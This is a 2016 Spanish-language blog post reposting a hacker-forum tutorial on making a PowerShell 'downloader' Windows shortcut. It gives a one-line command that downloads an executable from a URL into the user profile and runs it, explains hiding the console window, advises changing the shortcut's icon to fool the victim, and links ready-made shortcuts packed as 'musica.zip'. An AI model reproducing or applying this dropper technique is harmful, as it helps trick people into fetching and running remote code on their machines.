---
layout: post
title: "Creando un Downloader con PowerShell"
date: 2016-03-18
tags: ["2016"]
---


Bueno este tutorial es de mi amigo Mad-Antrax el cual es puso en el foro el hacker.net<br />
<br />
como funcionara nuestro downloader, para eso crearemos un acceso directo en el cual le pondremos la siguiente linea:<br />
<br />
<div style="overflow-x: scroll;overflow-y: hidden;background-color: #333;">
<pre class="prettyprint"><code class="js">&nbsp;&nbsp;   
C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -command "&amp;{$dec=$env:userprofile+'\tmp.exe';(New-Object System.Net.WebClient).Downloadfile('https://live.sysinternals.com/procexp.exe',$dec);Start-Process $dec}"
</code></pre></div>
<br />
bueno primero creamos el acceso directo, yo lo creare en mi escritorio<br />
<br />
doy clic derecho, luego en nuevo y crear acceso directo:<br />
<br />
<br />
<div class="separator" style="clear: both; text-align: center;">
<a href="/imagenes/troll.png" imageanchor="1" style="margin-left: 1em; margin-right: 1em;"><img border="0" height="336" src="/imagenes/troll.png" width="400" /></a></div>
<br />
<br />
luego nos aparecerá la siguiente ventana y pegamos la linea anterior:<br />
<br />
<br />
<div class="separator" style="clear: both; text-align: center;">
<a href="/imagenes/troll.png" imageanchor="1" style="margin-left: 1em; margin-right: 1em;"><img border="0" height="288" src="/imagenes/troll.png" width="400" /></a></div>
<br />
<br />
después de eso daremos clic en siguiente y para luego clic en finalizar.<br />
<br />
ahora lo pueden ejecutar asiendo doble clic sobre el, al principio nos mostrara una ventana negra pero eso se puede arreglar con tan solo modificando las propiedades del acceso directo<br />
<br />
<div class="separator" style="clear: both; text-align: center;">
<a href="/imagenes/troll.png" imageanchor="1" style="margin-left: 1em; margin-right: 1em;"><img border="0" height="320" src="/imagenes/troll.png" width="235" /></a></div>
<br />
<br />
ahora si quieren engañar ala victima pueden cambiarle el icono al acceso directo, en la imagen de arriba lo señalo.<br />
<br />
<br />
Este es el link de Mad-Antrax que es puso en el foro, en el cual podrán descargar el acceso directo ya hecho:<br />
<br />
<a href="http://www.mediafire.com/download/kj3mtepo8h6zypu/musica.zip">http://www.mediafire.com/download/kj3mtepo8h6zypu/musica.zip</a><br />
<br />
pero por si el link se cae pondré el mio y perdonen si le pongo acortador:<br />
<br />
<a href="http://www.mediafire.com/download/nrxh78y25n6tqw0/musica.zip">http://www.mediafire.com/download/nrxh78y25n6tqw0/musica.zip</a><br />
<br />
Bueno saludos Flamer<br />
<br />
<br />
<br />
<br />
<br />